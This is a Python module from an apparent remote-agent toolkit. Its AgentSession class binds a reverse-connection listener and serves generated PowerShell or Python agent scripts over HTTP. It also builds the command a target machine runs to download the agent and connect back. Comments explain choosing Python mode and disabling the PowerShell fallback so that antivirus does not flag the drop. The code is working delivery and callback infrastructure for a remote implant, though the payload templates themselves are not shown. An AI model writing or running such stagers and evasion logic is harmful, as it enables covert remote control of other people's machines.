# -*- coding: utf-8 -*-
"""一次投放的完整生命周期：脚本分发服务 + 反连监听 + 部署衔接（AgentSession）。"""
from __future__ import annotations

from oseasy_toolkit.features.agent.client import AgentError
from oseasy_toolkit.features.agent.listener import AgentListener
from oseasy_toolkit.features.agent.script_server import ScriptServer
from oseasy_toolkit.features.agent.templates import build_agent_cmd3, build_agent_script
from oseasy_toolkit.features.agent.templates_py import build_py_cmd3, build_py_script


SESSION_IDLE = "idle"
SESSION_WAITING = "waiting"
SESSION_ONLINE = "online"
SESSION_CLOSED = "closed"


class AgentSession(object):
    """管理一次投放用到的脚本服务与反连监听，避免重复点击泄漏端口。"""

    def __init__(self, bind="0.0.0.0", http_port=0, rev_port=0, exfil_port=0,
                 accept_timeout=120, on_log=None, on_agent=None,
                 mode="powershell", interp="auto", py_exe="",
                 ps_fallback=False):
        # exfil_port 已废弃：保留形参以兼容 cli.py 与 gui 的调用，传 0 即可
        # （回传 HTTP 端口没有任何目标端生产者，服务已删除）。
        self.bind = bind
        self.mode = mode if mode in ("powershell", "python") else "powershell"
        self.interp = interp or "auto"
        # 目标机 python 的绝对路径（空 = 按解释器名走 PATH）
        self.py_exe = (py_exe or "").strip()
        # python 模式失败后是否回退 PowerShell。默认关：用户换 Python 模式
        # 往往就是因为 powershell 被杀软拦（SysWOW64\WindowsPowerShell 弹窗），
        # 兜底命令里带 powershell 等于把报毒点请回来，只能按需打开。
        self.ps_fallback = bool(ps_fallback)
        self.script_path = "/agent.ps1"
        self.want_http = int(http_port or 0)
        self.want_rev = int(rev_port or 0)
        self.accept_timeout = accept_timeout
        self.on_log = on_log or (lambda text, tag="info": None)
        self.on_agent = on_agent or (lambda agent: None)
        self.script_srv = None
        self.listener = None
        self.agent = None
        self.state = SESSION_IDLE
        self.http_port = 0
        self.rev_port = 0
        self.error = None

    @property
    def running(self):
        return self.listener is not None and self.state in (SESSION_WAITING, SESSION_ONLINE)

    def start(self, srv_ip, rev_port=None):
        """启动脚本分发与反连监听；端口 0 表示自动挑选。返回实际端口。"""
        self.stop()
        self.state = SESSION_WAITING
        self.error = None
        want_http = int(self.want_http or 0)
        want_rev = int(rev_port or self.want_rev or 0)
        # 顺序很要紧：**先把反连监听绑上**，端口由系统分配（want_rev=0），绑完端口就定死
        # 了，再拿实际端口去生成脚本。旧实现是「先探测端口、再生成脚本、再分别绑定」，
        # 探测与绑定之间有空档，而且 Windows 的 SO_REUSEADDR 允许抢已监听的端口 ——
        # 多台设备同时投放时两台会绑到同一个端口，表现为「只有一台能连」。
        try:
            self.listener = AgentListener(self.bind, want_rev,
                                          on_agent=self._on_agent,
                                          on_log=self.on_log,
                                          accept_timeout=self.accept_timeout).start()
            self.rev_port = self.listener.port
        except OSError as exc:
            if not want_rev:
                self.state = SESSION_CLOSED
                self.error = "反连端口自动分配失败: %s" % exc
                raise AgentError(self.error)
            # 手填的端口被别的程序占着：换一个系统端口继续，别再让投放失败
            try:
                self.listener = AgentListener(
                    self.bind, 0, on_agent=self._on_agent, on_log=self.on_log,
                    accept_timeout=self.accept_timeout).start()
                self.rev_port = self.listener.port
                self.on_log("反连端口 %d 被占用，本次改用 %d"
                            % (want_rev, self.rev_port), "warn")
            except OSError as exc2:
                self.state = SESSION_CLOSED
                self.error = "反连端口 %d 不可用: %s" % (want_rev, exc2)
                raise AgentError(self.error)
        # 两份脚本都准备好：Python 模式的启动链末尾有 PowerShell 兜底，
        # 目标机解释器不对时它要能取到 PS 版脚本，否则兜底命令只会拿到 404。
        py_script = build_py_script(srv_ip, self.rev_port)
        ps_script = build_agent_script(srv_ip, self.rev_port)
        if self.mode == "python":
            self.script_path = "/agent.py"
            extra = {"/agent.ps1": ps_script}
            script = py_script
        else:
            self.script_path = "/agent.ps1"
            extra = {}
            script = ps_script
        try:
            self.script_srv = ScriptServer(self.bind, want_http, script,
                                           self.script_path, extra_paths=extra,
                                           on_log=self._srv_log).start()
            self.http_port = self.script_srv.port
        except OSError as exc:
            if want_http:
                try:
                    self.script_srv = ScriptServer(
                        self.bind, 0, script, self.script_path,
                        extra_paths=extra, on_log=self._srv_log).start()
                    self.http_port = self.script_srv.port
                    self.on_log("脚本 HTTP 端口 %d 被占用，本次改用 %d"
                                % (want_http, self.http_port), "warn")
                except OSError as exc2:
                    self.stop()
                    self.error = "脚本 HTTP 端口 %d 不可用: %s" % (want_http, exc2)
                    raise AgentError(self.error)
            else:
                self.stop()
                self.error = "脚本 HTTP 端口自动分配失败: %s" % exc
                raise AgentError(self.error)
        self.on_log("服务就绪：脚本 HTTP %d / 反连 %d"
                    % (self.http_port, self.rev_port), "info")
        # "exfil" 键保留恒为 0：cli.py 与 gui/pages/mmpc9030/agent/ 仍在读它
        return {"http": self.http_port, "exfil": 0, "rev": self.rev_port}

    def cmd3(self, srv_ip):
        """按当前模式生成在目标机拉起 Agent 的命令行。"""
        if self.mode == "python":
            return build_py_cmd3(srv_ip, self.http_port, self.interp,
                                 self.script_path,
                                 ps_path="/agent.ps1" if self.ps_fallback else None,
                                 exe=self.py_exe)
        return build_agent_cmd3(srv_ip, self.http_port, self.script_path)

    def _srv_log(self, text, tag="info"):
        """脚本下载日志（HTTP 线程回调）：交给上层切回主线程再写界面。"""
        try:
            self.on_log(text, tag)
        except Exception:
            pass

    def _on_agent(self, agent):
        self.agent = agent
        self.state = SESSION_ONLINE
        self.on_agent(agent)

    def wait(self, timeout=None):
        if self.listener is None:
            return False
        ok = self.listener.wait(timeout)
        if not ok:
            self.error = self.listener.error or "等待反连超时"
            return False
        # 双保险：即使某个 provider 的回调顺序反了，也不要让调用方拿到 None
        if self.agent is None and self.listener is not None:
            self.agent = self.listener.agent
            if self.agent is not None:
                self.state = SESSION_ONLINE
        return True

    def stop(self, close_agent=True):
        if close_agent and self.agent is not None:
            try:
                self.agent.bye()
                self.agent.close()
            except Exception:
                pass
        self.agent = None
        for srv in (self.listener, self.script_srv):
            if srv is not None:
                try:
                    srv.stop()
                except Exception:
                    pass
        self.listener = None
        self.script_srv = None
        if self.state != SESSION_CLOSED:
            self.state = SESSION_CLOSED
